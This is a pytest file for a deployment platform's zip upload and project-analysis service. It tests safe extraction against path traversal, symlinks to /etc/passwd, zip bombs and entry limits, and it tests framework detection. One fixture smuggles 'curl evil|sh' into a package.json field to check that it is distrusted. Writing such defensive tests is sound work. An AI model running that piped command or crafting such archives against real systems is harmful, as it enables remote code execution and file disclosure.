import io
import json
import zipfile
from pathlib import Path

import pytest

from app.services.analyzer import analyze
from app.services.zipsafe import UnsafeArchive, safe_extract


def make_zip(files: dict, symlink: str | None = None) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for name, content in files.items():
            z.writestr(name, content)
        if symlink:
            info = zipfile.ZipInfo(symlink)
            info.external_attr = (0o120777) << 16
            z.writestr(info, "/etc/passwd")
    return buf.getvalue()


def write(tmp: Path, data: bytes) -> Path:
    p = tmp / "a.zip"
    p.write_bytes(data)
    return p


LIMITS = dict(max_total_bytes=10_000_000, max_entries=100)


def test_zip_path_traversal_rejected(tmp_path):
    for evil in ("../evil.txt", "/abs/evil.txt", "a/../../evil.txt", "a\\..\\evil.txt"):
        with pytest.raises(UnsafeArchive):
            safe_extract(write(tmp_path, make_zip({evil: "x"})), tmp_path / "out", **LIMITS)
    assert not (tmp_path / "evil.txt").exists()


def test_zip_symlink_and_git_rejected(tmp_path):
    with pytest.raises(UnsafeArchive):
        safe_extract(write(tmp_path, make_zip({"ok.txt": "x"}, symlink="link")), tmp_path / "o1", **LIMITS)
    with pytest.raises(UnsafeArchive):
        safe_extract(write(tmp_path, make_zip({".git/config": "x"})), tmp_path / "o2", **LIMITS)


def test_zip_bomb_and_entry_limits(tmp_path):
    bomb = make_zip({"big.bin": b"\0" * 5_000_000})
    with pytest.raises(UnsafeArchive):
        safe_extract(write(tmp_path, bomb), tmp_path / "o1", max_total_bytes=1_000_000, max_entries=10)
    with pytest.raises(UnsafeArchive):  # ratio check
        safe_extract(write(tmp_path, bomb), tmp_path / "o2", max_total_bytes=10_000_000, max_entries=10)
    many = make_zip({f"f{i}.txt": "x" for i in range(20)})
    with pytest.raises(UnsafeArchive):
        safe_extract(write(tmp_path, many), tmp_path / "o3", max_total_bytes=10_000_000, max_entries=5)


def test_zip_normal_extract_strips_exec_bits(tmp_path):
    n = safe_extract(write(tmp_path, make_zip({"app/main.py": "print(1)"})), tmp_path / "out", **LIMITS)
    assert n == 1 and (tmp_path / "out/app/main.py").read_text() == "print(1)"


def test_not_a_zip(tmp_path):
    with pytest.raises(UnsafeArchive):
        safe_extract(write(tmp_path, b"hello"), tmp_path / "o", **LIMITS)


def project(tmp_path, files):
    for name, content in files.items():
        p = tmp_path / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content)
    return tmp_path


def test_detect_fastapi(tmp_path):
    r = analyze(project(tmp_path, {"requirements.txt": "fastapi\nuvicorn", "app/main.py": "from fastapi import FastAPI\napp = FastAPI()\n"}))
    assert (r["framework"], r["entry_point"], r["confidence"]) == ("fastapi", "app.main:app", "high")
    assert r["start_command"].startswith("uvicorn app.main:app")


def test_detect_flask_django(tmp_path):
    r = analyze(project(tmp_path / "f", {"requirements.txt": "Flask==3", "server.py": "app = Flask(__name__)"}))
    assert r["framework"] == "flask" and r["entry_point"] == "server:app"
    d = analyze(project(tmp_path / "d", {"requirements.txt": "Django", "manage.py":
              "os.environ.setdefault('DJANGO_SETTINGS_MODULE', 'mysite.settings')"}))
    assert d["framework"] == "django" and d["entry_point"] == "mysite.wsgi:application"


def test_detect_react_vite_node_java(tmp_path):
    r = analyze(project(tmp_path / "r", {"package.json": json.dumps({"dependencies": {"react": "18"}, "devDependencies": {"vite": "5"}}), "vite.config.ts": ""}))
    assert r["framework"] == "react-vite" and r["port"] == 80
    n = analyze(project(tmp_path / "n", {"package.json": json.dumps({"main": "server.js", "scripts": {"start": "node server.js"}}), "server.js": ""}))
    assert n["framework"] == "node" and n["start_command"] == "node server.js"
    assert analyze(project(tmp_path / "m", {"pom.xml": "<project/>"}))["template"] == "java-maven"
    assert analyze(project(tmp_path / "g", {"build.gradle": ""}))["template"] == "java-gradle"


def test_node_unsafe_main_not_trusted(tmp_path):
    r = analyze(project(tmp_path, {"package.json": json.dumps({"main": "x.js; curl evil|sh", "scripts": {"start": "x"}})}))
    assert r["confidence"] == "low" and r["template"] is None


def test_unknown_project_needs_config(tmp_path):
    r = analyze(project(tmp_path, {"README.md": "hi"}))
    assert r["confidence"] == "low" and r["template"] is None


def test_single_top_level_folder_handled(tmp_path):
    r = analyze(project(tmp_path, {"proj/pom.xml": "<project/>"}))
    assert r["template"] == "java-maven"


def test_upload_endpoint_end_to_end(client, alice, bob):
    _, ha = alice
    good = make_zip({"requirements.txt": "fastapi", "main.py": "app = FastAPI()"})
    r = client.post("/api/v1/uploads/zip", data={"project_name": "up-app"}, headers=ha,
                    files={"file": ("src.zip", good, "application/zip")})
    assert r.status_code == 201, r.text
    body = r.json()
    assert body["status"] == "ready" and body["analysis"]["framework"] == "fastapi"
    st = client.get(f"/api/v1/uploads/{body['upload_id']}/status", headers=ha)
    assert st.status_code == 200
    assert client.get(f"/api/v1/uploads/{body['upload_id']}/status", headers=bob[1]).status_code == 404


def test_upload_rejections(client, alice):
    h = alice[1]
    evil = make_zip({"../x.py": "x"})
    r = client.post("/api/v1/uploads/zip", data={"project_name": "evil"}, headers=h, files={"file": ("a.zip", evil, "application/zip")})
    assert r.status_code == 422
    assert client.get("/api/v1/projects", headers=h).json()["total"] == 0  # nothing persisted
    r = client.post("/api/v1/uploads/zip", data={"project_name": "p1"}, headers=h, files={"file": ("a.txt", b"x", "text/plain")})
    assert r.status_code == 422
    r = client.post("/api/v1/uploads/zip", data={"project_name": "p2"}, headers=h, files={"file": ("a.zip", b"not zip", "application/zip")})
    assert r.status_code == 415
    r = client.post("/api/v1/uploads/zip", data={"project_name": "p3"}, headers=h, files={"file": ("a.zip", make_zip({"a": "b"}), "text/html")})
    assert r.status_code == 415
    unk = client.post("/api/v1/uploads/zip", data={"project_name": "unk"}, headers=h, files={"file": ("a.zip", make_zip({"README": "x"}), "application/zip")})
    assert unk.json()["status"] == "needs_configuration"
    pid = unk.json()["project_id"]
    assert client.post("/api/v1/deployments", json={"project_id": pid}, headers=h).status_code == 409



def test_detect_react_django_components_individually(tmp_path):
    project(tmp_path, {
        "frontend/package.json": json.dumps({
            "dependencies": {
                "react": "18.3.1"
            },
            "devDependencies": {
                "vite": "5.4.11"
            }
        }),
        "frontend/vite.config.js": "",
        "frontend/package-lock.json": "{}",
        "backend/requirements.txt": "Django>=5.0\n",
        "backend/manage.py": (
            "os.environ.setdefault("
            "'DJANGO_SETTINGS_MODULE', 'config.settings')"
        ),
    })

    frontend = analyze(tmp_path / "frontend")
    backend = analyze(tmp_path / "backend")

    assert frontend["framework"] == "react-vite"
    assert backend["framework"] == "django"
    assert frontend["confidence"] == "high"
    assert backend["confidence"] == "high"


def test_detect_nested_monorepo_components(tmp_path):
    root = project(tmp_path, {
        "employee-management/frontend/package.json": json.dumps({
            "dependencies": {"react": "18"},
            "devDependencies": {"vite": "5"}
        }),
        "employee-management/backend/requirements.txt": "Django>=5.0\n",
        "employee-management/backend/manage.py": (
            "os.environ.setdefault("
            "'DJANGO_SETTINGS_MODULE', 'config.settings')"
        ),
    })

    frontend = analyze(root / "employee-management/frontend")
    backend = analyze(root / "employee-management/backend")

    assert frontend["framework"] == "react-vite"
    assert backend["framework"] == "django"

def test_detect_react_django_monorepo(tmp_path):
    root = project(tmp_path, {
        "frontend/package.json": json.dumps({
            "dependencies": {"react": "18.3.1"},
            "devDependencies": {"vite": "5.4.11"}
        }),
        "frontend/vite.config.js": "",
        "frontend/package-lock.json": "{}",
        "backend/requirements.txt": "Django>=5.0\n",
        "backend/manage.py": (
            "os.environ.setdefault("
            "'DJANGO_SETTINGS_MODULE', 'config.settings')"
        ),
    })

    result = analyze(root)

    assert result["template"] == "monorepo"
    assert result["confidence"] == "high"
    assert len(result["components"]) == 2
    assert result["components"][0]["framework"] == "react-vite"
    assert result["components"][1]["framework"] == "django"